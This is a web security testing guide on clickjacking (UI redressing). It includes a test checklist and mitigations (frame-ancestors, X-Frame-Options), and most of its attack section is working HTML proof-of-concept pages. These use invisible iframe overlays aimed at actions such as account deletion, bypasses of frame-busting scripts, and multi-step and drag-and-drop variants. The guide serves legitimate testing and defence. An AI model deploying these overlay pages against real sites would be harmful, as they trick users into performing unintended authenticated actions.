# Clickjacking (UI Redressing)

> **OWASP Mapping:** WSTG-CLNT-04 — Testing for Clickjacking
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-1021
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

Clickjacking (also known as UI redressing) tricks users into clicking on hidden or disguised elements by overlaying an invisible iframe containing the target application over an attacker-controlled page. The victim believes they are interacting with the attacker's page, but their clicks are actually directed at the framed target application. Since the interaction occurs within the user's authenticated session on the target site, any action they can perform becomes exploitable — from changing account settings to authorizing financial transactions.

Clickjacking bypasses CSRF protections because the user genuinely performs the action (with valid tokens and cookies) through the real application interface. The attack becomes especially dangerous when combined with social engineering to guide multi-step interactions or when targeting single-click high-impact actions like "Delete Account" or "Grant Permission."

## Technical Deep-Dive

### Testing for Frame Protection

#### X-Frame-Options Header

Check the HTTP response for:

```
X-Frame-Options: DENY              — Cannot be framed by any site
X-Frame-Options: SAMEORIGIN        — Can only be framed by same origin
X-Frame-Options: ALLOW-FROM uri    — Can be framed by specified URI (deprecated)
```

Testing:

```html
<iframe src="https://target.com/sensitive-action" width="500" height="500"></iframe>
```

If the page renders in the iframe, it is frameable.

Key observations:

- `ALLOW-FROM` is not supported in Chrome or Safari — if the application relies solely on `ALLOW-FROM`, it is vulnerable in those browsers
- `X-Frame-Options` only applies to the top-level frame — nested framing can sometimes bypass it
- The header must be present on every frameable response, not just the main page
- Some pages may lack the header while others have it (inconsistent protection)

#### CSP frame-ancestors Directive

The modern replacement for `X-Frame-Options`:

```
Content-Security-Policy: frame-ancestors 'none';            — Equivalent to DENY
Content-Security-Policy: frame-ancestors 'self';            — Equivalent to SAMEORIGIN
Content-Security-Policy: frame-ancestors https://trusted.com;  — Specific origin
```

Testing considerations:

- `frame-ancestors` takes precedence over `X-Frame-Options` when both are present
- Check if CSP is delivered via HTTP header or `<meta>` tag — `frame-ancestors` in `<meta>` tags is **ignored** by browsers
- Test with and without the CSP header to understand the actual protection

#### JavaScript Frame-Busting Scripts

Legacy frame-busting code:

```javascript
if (top !== self) {
  top.location = self.location;
}
```

Bypass techniques:

```html
<!-- Prevent frame-busting via sandbox attribute -->
<iframe src="https://target.com" sandbox="allow-forms allow-scripts"></iframe>

<!-- Override top.location with onbeforeunload -->
<script>
window.onbeforeunload = function() { return false; };
</script>
<iframe src="https://target.com"></iframe>

<!-- Double framing bypass -->
<iframe src="attacker-middle.html">
  <!-- attacker-middle.html contains: -->
  <!-- <iframe src="https://target.com"></iframe> -->
</iframe>
```

The `sandbox` attribute is the most reliable bypass because it restricts the framed page's ability to navigate the top frame, while `allow-forms` and `allow-scripts` preserve the functionality needed for the attack.

### Clickjacking PoC Creation

#### Basic Overlay PoC

```html
<!DOCTYPE html>
<html>
<head>
<title>Win a Prize!</title>
<style>
  #target-iframe {
    position: relative;
    width: 500px;
    height: 400px;
    opacity: 0.0001;  /* Nearly invisible */
    z-index: 2;
  }
  #decoy {
    position: absolute;
    top: 0;
    left: 0;
    width: 500px;
    height: 400px;
    z-index: 1;
  }
  #decoy button {
    position: absolute;
    top: 185px;   /* Align with target's button */
    left: 120px;
    padding: 15px 30px;
    font-size: 18px;
    cursor: pointer;
  }
</style>
</head>
<body>
  <div style="position: relative;">
    <div id="decoy">
      <h1>Congratulations! You won!</h1>
      <button>Claim Prize</button>
    </div>
    <iframe id="target-iframe" src="https://target.com/delete-account"></iframe>
  </div>
</body>
</html>
```

#### Development/Alignment PoC

During development, use partial opacity to align elements:

```html
<style>
  #target-iframe {
    position: relative;
    width: 500px;
    height: 400px;
    opacity: 0.3;  /* Visible for alignment, set to 0.0001 for actual exploit */
    z-index: 2;
  }
</style>
```

#### Positioning the Iframe

Use negative margins and overflow hidden to show only the target button:

```html
<div style="position: relative; width: 200px; height: 50px; overflow: hidden;">
  <iframe src="https://target.com/settings"
    style="position: absolute; top: -300px; left: -150px; width: 800px; height: 600px;
           opacity: 0.0001; z-index: 2;">
  </iframe>
  <button style="position: absolute; top: 0; left: 0; z-index: 1;">Click Me</button>
</div>
```

### Multi-Step Clickjacking

For actions requiring multiple clicks (e.g., confirmation dialogs):

```html
<style>
  iframe { position: absolute; opacity: 0.0001; z-index: 2; }
  .step { display: none; }
  .step.active { display: block; }
</style>

<div id="step1" class="step active">
  <h1>Step 1: Click here to start</h1>
  <button onclick="nextStep()">Start</button>
  <iframe src="https://target.com/settings" style="top:0;left:0;width:800px;height:600px;"></iframe>
</div>

<div id="step2" class="step">
  <h1>Step 2: Confirm your entry</h1>
  <button>Confirm</button>
  <iframe src="https://target.com/settings" style="top:0;left:0;width:800px;height:600px;"></iframe>
</div>

<script>
function nextStep() {
  document.getElementById('step1').classList.remove('active');
  document.getElementById('step2').classList.add('active');
}
</script>
```

### Drag-and-Drop Attacks

HTML5 drag-and-drop can be abused for more sophisticated clickjacking:

```html
<div id="drag-source" draggable="true"
     ondragstart="event.dataTransfer.setData('text/plain', 'attacker-controlled-data')">
  Drag this prize to the box!
</div>

<div style="position: relative;">
  <div id="decoy-target" style="width:200px;height:200px;border:2px dashed gray;z-index:1;">
    Drop here
  </div>
  <iframe src="https://target.com/upload-form"
    style="position:absolute;top:0;left:0;opacity:0.0001;z-index:2;width:400px;height:400px;">
  </iframe>
</div>
```

This can trick users into dragging data into form fields within the framed application.

### Clickjacking + CSRF Combination

When CSRF tokens prevent direct request forgery but the page is frameable:

1. Frame the target page (which contains valid CSRF tokens)
2. Overlay the frame with a decoy
3. The victim clicks the real button on the real page, submitting the real CSRF token
4. The action succeeds because it is a legitimate user interaction

This bypasses: CSRF tokens, SameSite cookies, Referer checks, Origin checks — because the request originates from the legitimate page.

### Partial Overlay Attacks

Instead of making the entire iframe invisible, overlay only specific portions:

```html
<div style="position: relative;">
  <iframe src="https://target.com/account"
    style="width: 800px; height: 600px; border: none; z-index: 1;">
  </iframe>
  <!-- Cover everything except the "Delete Account" button -->
  <div style="position:absolute;top:0;left:0;width:800px;height:500px;
              background:white;z-index:2;">
    <h1>Please confirm your identity</h1>
    <p>Click the button below to verify your account</p>
  </div>
</div>
```

The user sees the attacker's text but the actual clickable area is the target application's button.

### Mobile Clickjacking

Mobile-specific considerations:

- **Tap events**: Mobile users tap rather than click. Ensure the overlay is properly sized for touch targets.
- **Viewport scaling**: Use `viewport` meta tag to control scaling:
  ```html
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  ```
- **Touch-based drag**: Mobile drag attacks are less practical due to scroll behavior
- **Long-press context menus**: Can interfere with the attack on some browsers
- **In-app browsers**: Social media in-app browsers may have different iframe handling

### Burp Suite: Clickbandit

Burp Clickbandit automates clickjacking PoC creation:

1. In Burp, go to Burp > Burp Clickbandit
2. Copy the Clickbandit script
3. Open the target page in Burp's browser
4. Paste the script into the browser console
5. Click "Start" to enter recording mode
6. Perform the actions you want the victim to replicate
7. Click "Finish" to generate the PoC
8. Clickbandit produces a ready-to-use HTML exploit page

Benefits of Clickbandit over manual PoC:

- Automatically calculates iframe positioning
- Handles multi-step click sequences
- Generates clean, portable HTML output
- Accounts for dynamic page elements

### Testing Checklist

```
[ ] Check X-Frame-Options header on target page
[ ] Check CSP frame-ancestors directive
[ ] Verify header is present on all sensitive pages (not just homepage)
[ ] Test if frame-ancestors is in HTTP header (not just meta tag)
[ ] Test iframe embedding in attacker-controlled page
[ ] Check if sandbox attribute bypasses frame-busting JS
[ ] Identify high-value single-click actions
[ ] Test multi-step action sequences
[ ] Verify cookie SameSite attributes
[ ] Document impact (what actions can be forged)
```

## Detection & Mitigation Awareness

Effective mitigations:

| Mitigation | Strength | Notes |
|---|---|---|
| CSP frame-ancestors 'none' | Strong | Must be in HTTP header, not meta tag |
| X-Frame-Options: DENY | Strong | Legacy but widely supported |
| Both headers combined | Strongest | CSP for modern browsers, XFO for older |
| JavaScript frame-busting | Weak | Bypassable with sandbox attribute |
| SameSite=Strict cookies | Partial | Only helps if framing causes cross-site context |

Detection indicators:

- Users reporting unexpected actions on their accounts
- Referrer logs showing framing from external origins
- CSP frame-ancestors violation reports

## Cross-References

- [CSRF](csrf.md) — Clickjacking as a CSRF token bypass technique
- [CSP Bypass](csp-bypass.md) — Bypassing frame-ancestors and other CSP directives
- [OAuth/OIDC Attacks](../04-authentication-attacks/oauth-oidc-attacks.md) — Clickjacking OAuth consent screens

## References

- OWASP Testing Guide: Testing for Clickjacking (WSTG-CLNT-04)
- PortSwigger Web Security Academy: Clickjacking
- CWE-1021: Improper Restriction of Rendered UI Layers
- OWASP Clickjacking Defense Cheat Sheet
- Burp Clickbandit documentation
